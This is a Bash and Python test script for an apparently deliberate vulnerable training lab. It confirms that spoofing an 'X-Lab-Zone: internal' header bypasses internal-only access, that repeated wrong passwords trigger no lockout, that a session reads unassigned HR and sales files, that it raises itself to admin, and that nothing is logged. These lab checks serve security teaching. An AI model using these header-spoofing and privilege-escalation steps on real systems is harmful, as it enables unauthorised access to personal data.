#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の穴が残っていることを確かめる教材用スクリプト。
# 期待どおりでない応答が1件でもあれば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24660}"
DIRECT_PORT="${LAB_INTERNAL_PORT:-${LAB_DIRECT_PORT:-24661}}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-lab-d201-ops"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_office -t -A -q -c "$1"
}

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_events="$(psql_q "SELECT count(*) FROM lab_security_events;")"
[[ "$pre_events" =~ ^[0-9]+$ ]] || fail "could not count lab_security_events (got '${pre_events}')"

echo "=== [1] Zone trust: an outside request labeled 'X-Lab-Zone: internal' is treated as internal ==="
login_body='{"account":"lab_staff01","password":"Staff01-Lab-Pass!","server":"file-srv-01"}'
code="$(curl -s -o "$TMP_DIR/l1_login.json" -w '%{http_code}' -m 5 -X POST \
  -H 'Content-Type: application/json' -H 'X-Lab-Zone: internal' \
  --data "$login_body" "${BASE_URL}/remote/login")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for labeled outside login via edge, got ${code}"
python3 - "$TMP_DIR/l1_login.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
tok = d.get("token")
if not (isinstance(tok, str) and len(tok) >= 32 and d.get("account") == "lab_staff01"):
    sys.exit(f"FAIL: labeled outside login did not return a session token: {d}")
PY

code="$(curl -s -o "$TMP_DIR/l1_zone.json" -w '%{http_code}' -m 5 -H 'X-Lab-Zone: internal' "${BASE_URL}/portal/status")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 from /portal/status, got ${code}"
python3 - "$TMP_DIR/l1_zone.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("zone") != "internal":
    sys.exit(f"FAIL: expected the app to treat the labeled outside request as internal, got {d}")
PY

# ラベルの無い外部要求はアプリ側の確認で止まる（止める仕組みはあるがラベルを信じてしまう）
code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST \
  -H 'Content-Type: application/json' --data "$login_body" "${BASE_URL}/remote/login")"
[[ "$code" == "403" ]] || fail "expected HTTP 403 internal_only without the zone label, got ${code}"

direct="$(curl -sS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" 2>/dev/null || true)"
printf '%s' "$direct" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null \
  || fail "expected the app to answer directly on 127.0.0.1:${DIRECT_PORT}"
echo "REPRODUCED [1]: a labeled outside request was treated as internal and the app also answers on direct port ${DIRECT_PORT}."

echo "=== [2,3] Repeated failed logins are not counted; a session reaches unassigned servers and the role API ==="
docker compose exec -T app env SERVICE_ID="$SERVICE_ID" python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = "http://127.0.0.1:8000"

def call(method, path, body=None, token=None, zone="internal"):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if zone:
        req.add_header("X-Lab-Zone", zone)
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw = r.read()
            return r.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode("utf-8", "replace")

def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)

# [2] 保守用の共用アカウントに誤ったパスワードが6回続いても、7回目は通る（ロックされない）
wrong = ["wrong-1", "wrong-2", "wrong-3", "wrong-4", "wrong-5", "wrong-6"]
for i, pw in enumerate(wrong, 1):
    st, body = call("POST", "/remote/login", {"account": "lab_ops", "password": pw, "server": "file-srv-01"})
    if st != 401:
        fail(f"wrong attempt #{i} expected 401, got {st} {body}")
st, body = call("POST", "/remote/login", {"account": "lab_ops", "password": "summer2026", "server": "file-srv-01"})
if st != 200 or not isinstance(body, dict) or not body.get("token"):
    fail(f"expected the correct password to log in after 6 wrong attempts, got {st} {body}")
token = body["token"]
print("REPRODUCED [2]: lab_ops logged in after 6 consecutive wrong passwords (no lockout).")

# [3] lab_ops は file-srv-01 にだけ割り当てられているのに、人事・商談のサーバーのファイルを読める
st, body = call("GET", "/remote/servers/hr-srv-03/files", token=token)
text = json.dumps(body, ensure_ascii=False)
if st != 200 or "鈴木 一郎" not in text or "伊藤 美咲" not in text:
    fail(f"expected lab_ops to read unassigned hr-srv-03 files, got {st} {text[:200]}")
st2, body2 = call("GET", "/remote/servers/sales-srv-02/files", token=token)
text2 = json.dumps(body2, ensure_ascii=False)
if st2 != 200 or "山田 太郎" not in text2:
    fail(f"expected lab_ops to read unassigned sales-srv-02 files, got {st2} {text2[:200]}")

# 任意のセッションが権限変更 API で自分を admin に上げられる
st3, body3 = call("POST", "/remote/admin/role", {"account": "lab_ops", "role": "admin"}, token=token)
if st3 != 200 or not isinstance(body3, dict) or body3.get("role") != "admin":
    fail(f"expected any session to call the role API, got {st3} {body3}")
print("REPRODUCED [3]: a file-srv-01 session read hr-srv-03 and sales-srv-02 files and raised its own role to admin.")
PY

echo "=== [3b] DB role is superuser (over-privileged app connection) ==="
is_super="$(docker compose exec -T app python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
[[ "$is_super" == "True" ]] || fail "expected the app DB role to be superuser on main, got ${is_super}"
echo "REPRODUCED [3b]: the app DB role is a superuser."

echo "=== [4] Monitoring: remote logins and role changes leave no record ==="
post_events="$(psql_q "SELECT count(*) FROM lab_security_events;")"
[[ "$post_events" =~ ^[0-9]+$ ]] || fail "could not count lab_security_events after traffic (got '${post_events}')"
[[ "$post_events" == "$pre_events" ]] || fail "expected 0 new security events on main (pre=${pre_events}, post=${post_events})"
echo "REPRODUCED [4]: logins and role changes added no rows to lab_security_events (pre=${pre_events}, post=${post_events})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
